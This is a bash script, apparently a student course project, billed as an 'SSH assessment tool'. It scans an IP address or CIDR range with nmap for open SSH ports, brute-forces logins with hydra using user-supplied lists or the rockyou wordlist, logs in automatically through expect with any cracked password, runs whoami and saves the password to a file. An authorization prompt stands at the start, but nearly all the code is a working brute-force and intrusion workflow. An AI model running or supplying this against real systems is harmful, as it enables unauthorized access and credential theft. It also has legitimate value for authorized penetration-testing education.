#!/bin/bash

#SSH assessment tool

# Educational project - John Bryce, NX201

#using regex to validate ip address 
# ---------------------------------------------------------------------------
# Configuration / defaults
# ---------------------------------------------------------------------------
octet='(25[0-5]|2[0-4][0-9]|1[0-9]{2}|[1-9]?[0-9])'
ipv4_regex="^${octet}\.${octet}\.${octet}\.${octet}$"
prefix_regex='(32|3[0-1]|[1-2][0-9]|[0-9])'
cidr_regex="^${octet}\.${octet}\.${octet}\.${octet}/${prefix_regex}$"
#clear old results so we start fresh each run
>hydra_results.txt
>ipscan.txt
>cidrscan.txt
#----------------------------------------------------------------------------
# checks that nmap, hydra and expect are installed before we start
check_dependencies() {
    for cmd in nmap hydra expect; do
        if ! command -v "$cmd" >/dev/null 2>&1; then
            echo "Error: $cmd is not installed. Please install it and try again."
            exit 1
        fi
    done
}

# requires the user to confirm they are authorized before any scanning starts
require_authorization() {
    echo "================================================================"
    echo " This tool scans networks and tests SSH credentials."
    echo " Only use it on systems you own or are authorized to test."
    echo "================================================================"
    read -p "Type YES to confirm you are authorized: " confirm
    confirm="${confirm^^}"  
    if [[ "$confirm" != "YES" ]]; then
        echo "Authorization not confirmed. Exiting."
        exit 1
    fi
}

#creating fuctions for anything the user will choose in the options
function usercred () {
	hydra  -L "$usernamefile" -P "$passwd" -M "$hosts_file" ssh -V > hydra_results.txt
}
#creating a function for the user export a password file
function userpass () {
	hydra -l "$username"  -P "$passwd" -M "$hosts_file" ssh -V > hydra_results.txt
} 
#creating a function for the user export a combined credentials file
function usercombined () {
	hydra -C "$creds" "$hosts_file" ssh -V >hydra_results.txt
}
#creating a function if the user choose to use the defult "rockyou" file
function rockyou () {
	hydra -l "$user" -P /usr/share/wordlists/rockyou.txt -M "$hosts_file" ssh -V >hydra_results.txt 
}
#validating the ip address and if the ip is valid the script will continue to scan
function ipnmap () {
	if [[ "$target" =~ $ipv4_regex ]];
		then
		host=$(nmap --open "$target"  -p "$port" | grep "report" |awk '{print $5}')
#using echo command to print the hosts are open to the port
		echo "found hosts 
$host"
#Redirecting output to a file by using echo and >
	echo "$host"> ipscan.txt
	else echo "invalid IP"
fi
}
# This function is used to scan cidr and validate
function cidr() {
	if [[ "$target" =~ $cidr_regex ]]; then
	c=$(nmap --open "$target"  -p "$port" | grep "report" |awk '{print $5}')
echo "found hosts 
$c"
#Redirecting output to a file by using echo and >
	echo "$c"> cidrscan.txt
else 
	echo "invalid CIDR"
fi
}
check_dependencies
require_authorization
#step 1: find exposure on your network
echo "======================================"
echo "       AUTO SSH BRUTE-FORCE TOOL      "
echo "======================================"
#using case to let the user choose the scanning option
echo "please choose a scanning method
a) scan by IP
b) scan by CIDR"
read option
#Handle possible user choices
case $option in
a)read -p "enter an ip:" target
  read -p "enter an SSH port [deafult 22]:" port
  #the line below used to define a deafult port
  port=${port:-22}
  ipnmap
;;
b)
echo "scan by CIDR" 
	read -p "please enter a CIDR (example 192.168.1.0/24):" target
	read -p "please enter a port [deafult 22]:" port
	#the line below used to define a deafult port
	port=${port:-22}
	cidr
	;; 
*) echo "YOU DIDNT CHOOSE A VALID OPTION"
exit
	;;
 esac
#This was the user input and validation part.
echo "please choose
a)hydra by your own cred files
b)hydra by your own password file
c)hydra by your own combined credentials file
d)hydra by deafult 'rockyou' file" 
read hydra
##Calling the appropriate functions inside each case branch
case $hydra in 
a) echo "please enter a usernames file (enter the full path):"
	read usernamefile
   echo "please enter a password file   (enter the full path):"
   read passwd
   echo "please enter the hosts file has been created by the scan you ran (enter the full path):"
   read hosts_file
   usercred
  ;;
b) echo "please enter a user name:"
read username 
   echo "please enter a password file (enter the full path):"
read passwd
   echo "please enter the hosts file has been created by the scan you ran (enter the full path):" 
read hosts_file
 userpass
 ;;
c)echo "please enter a combined credentials file (username:password) (enter the full path):" 
  read creds
   echo "please enter the hosts file has been created by the scan you ran (enter the full path):"
   read hosts_file
   usercombined
   ;;
d) echo "please enter a username:" 
    read user
   echo "please enter the hosts file has been created by the scan you ran (enter the full path):" 
   read hosts_file
rockyou "$user" "$hosts_file"
   ;;
*) echo "something went wrong"
  ;;
  esac
#Store the discovered credentials in variables for SSH login
sshlog=$(cat hydra_results.txt | grep "password:" | awk '{print $3}')
userssh=$(cat hydra_results.txt | grep "password:" |awk '{print $(NF-2)}')
sshpasswd=$(cat hydra_results.txt | grep "password:" |awk '{print $(NF-0)}')
export PATH="$HOME/.local/bin:$PATH"
#Pre-approve the server's SSH host key fingerprint 
#I used the expect command to automate the SSH login
#Check if Hydra found a password if so the script will continue 
if grep -qs "password:" "hydra_results.txt" ; then
expect -c "spawn ssh -o StrictHostKeyChecking=accept-new $userssh@$sshlog  ; 
expect password:; 
send \"$sshpasswd\r\";
expect -re {[$#>]}
send \"whoami\r\" 
expect -re {[$#>]}
send \"exit\r\"
expect eof
"
else echo "No Passwords were found"
fi
#automatically log in via SSH using expect run verification commands and exit
#output and reporting
if grep -qs "password:" "hydra_results.txt" ; then
echo "=========================================="
echo "         GHOSTLOGIN FINAL REPORT          "
echo "=========================================="
echo "hosts with open ssh port scanned:"
cat "$hosts_file"
echo "-------------------------------------------"
echo " succseful login: $userssh@$sshlog"
echo " password found : $sshpasswd"
echo " verification command (whoami) executed on $sshlog"
#exporting the password into a txt file 
dir_name="$(date +%F_%H-%M-%S)"
mkdir -p "$dir_name"
 cd "$dir_name" 
 echo "$sshpasswd" > "password.txt"
else 
echo "=========================================="
echo "         GHOSTLOGIN FINAL REPORT          "
echo "=========================================="
echo "hosts with open ssh port scanned:"
cat "$hosts_file"
echo "-------------------------------------------"
echo "failed to login : NO PASSWORDS WERE FOUND"
fi
